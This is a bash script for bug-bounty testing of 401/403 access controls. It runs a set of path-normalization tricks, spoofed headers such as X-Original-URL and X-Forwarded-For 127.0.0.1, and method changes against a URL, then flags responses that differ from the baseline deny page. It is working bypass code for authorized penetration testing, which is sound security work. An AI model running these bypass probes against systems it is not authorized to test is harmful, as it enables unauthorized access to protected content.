#!/usr/bin/env bash
# try_403_bypass.sh — run the path-normalization + header-override bypass set
# against a 401/403 URL and flag ONLY responses whose body differs from the
# baseline deny page (status alone is a false-positive magnet).
#
# Usage: try_403_bypass.sh https://target.example/admin [--ua "UA"] [--delay 0.3]
#
# Access-control TESTING on an authorized target: confirm the misconfiguration,
# capture the differing response as proof, then report. Do not roam the
# protected app beyond minimal proof.
set -euo pipefail

URL="${1:-}"; shift || true
UA="bugbounty-research"; DELAY="0.3"
while [ $# -gt 0 ]; do case "$1" in
  --ua) UA="$2"; shift;; --delay) DELAY="$2"; shift;;
  *) echo "unknown arg: $1"; exit 1;; esac; shift; done
[ -z "$URL" ] && { echo "usage: $0 https://target/path [--ua UA] [--delay 0.3]"; exit 1; }

base_path="$(printf '%s' "$URL" | sed -E 's#^https?://[^/]+##')"; [ -z "$base_path" ] && base_path="/"
origin="$(printf '%s' "$URL" | sed -E 's#(https?://[^/]+).*#\1#')"

hashbody() { sha1sum 2>/dev/null | cut -c1-12; }

# --- baseline ----------------------------------------------------------------
B_BODY="$(curl -sk -m 12 -A "$UA" "$URL" 2>/dev/null || true)"
B_STATUS="$(curl -sk -m 12 -A "$UA" -o /dev/null -w '%{http_code}' "$URL" 2>/dev/null || echo 000)"
B_SIZE=$(printf '%s' "$B_BODY" | wc -c)
B_HASH=$(printf '%s' "$B_BODY" | hashbody)
echo "[*] baseline: $URL -> $B_STATUS  ${B_SIZE}B  sha=$B_HASH"
echo "[*] a hit = status<400 AND body sha != baseline (real protected content), reproduced."
echo

report() { # $1=label $2=status $3=size $4=hash
  local flag=""
  if [[ "$2" =~ ^(2|3)[0-9][0-9]$ ]] && [ "$4" != "$B_HASH" ]; then flag="  <== CANDIDATE (body differs)"; fi
  printf "  %-42s %-5s %-7s %-13s%s\n" "$1" "$2" "${3}B" "$4" "$flag"
}

probe_url() { # $1=label $2=full-url
  local body st sz h
  body="$(curl -sk -m 12 -A "$UA" "$2" 2>/dev/null || true)"
  st="$(curl -sk -m 12 -A "$UA" -o /dev/null -w '%{http_code}' "$2" 2>/dev/null || echo 000)"
  sz=$(printf '%s' "$body" | wc -c); h=$(printf '%s' "$body" | hashbody)
  report "$1" "$st" "$sz" "$h"; sleep "$DELAY"
}
probe_hdr() { # $1=label $2=header
  local body st sz h
  body="$(curl -sk -m 12 -A "$UA" -H "$2" "$URL" 2>/dev/null || true)"
  st="$(curl -sk -m 12 -A "$UA" -H "$2" -o /dev/null -w '%{http_code}' "$URL" 2>/dev/null || echo 000)"
  sz=$(printf '%s' "$body" | wc -c); h=$(printf '%s' "$body" | hashbody)
  report "hdr:$1" "$st" "$sz" "$h"; sleep "$DELAY"
}

echo "-- path normalization --"
for p in "/" "/." "/./" "//" "/%2e/" "%20" "%09" "%00" "..;/" "/..;/" ";/" ".json" ".html" ";.css" "~" "/*"; do
  probe_url "path:${base_path}${p}" "${origin}${base_path}${p}"
done
probe_url "path:/.;${base_path}"      "${origin}/.;${base_path}"
probe_url "path:upper" "${origin}$(printf '%s' "$base_path" | tr 'a-z' 'A-Z')"

echo "-- header overrides --"
probe_hdr "X-Original-URL"            "X-Original-URL: ${base_path}"
probe_hdr "X-Rewrite-URL"             "X-Rewrite-URL: ${base_path}"
probe_hdr "X-Forwarded-For"           "X-Forwarded-For: 127.0.0.1"
probe_hdr "X-Forwarded-Host"          "X-Forwarded-Host: localhost"
probe_hdr "X-Custom-IP-Authorization" "X-Custom-IP-Authorization: 127.0.0.1"
probe_hdr "X-Originating-IP"          "X-Originating-IP: 127.0.0.1"
probe_hdr "X-Remote-IP"               "X-Remote-IP: 127.0.0.1"
probe_hdr "X-Client-IP"               "X-Client-IP: 127.0.0.1"
probe_hdr "Referer-self"             "Referer: ${URL}"

echo "-- method / version --"
for m in POST HEAD OPTIONS; do
  body="$(curl -sk -m 12 -A "$UA" -X "$m" "$URL" 2>/dev/null || true)"
  st="$(curl -sk -m 12 -A "$UA" -X "$m" -o /dev/null -w '%{http_code}' "$URL" 2>/dev/null || echo 000)"
  report "method:$m" "$st" "$(printf '%s' "$body" | wc -c)" "$(printf '%s' "$body" | hashbody)"; sleep "$DELAY"
done
v10_st="$(curl -sk -m 12 -A "$UA" --http1.0 -o /dev/null -w '%{http_code}' "$URL" 2>/dev/null || echo 000)"
echo "  http/1.0 -> $v10_st"

echo
echo "[*] Confirm any CANDIDATE: re-run it, diff the body vs baseline, ensure it returns"
echo "    PROTECTED content (not a generic error/login). Same body hash = false positive."
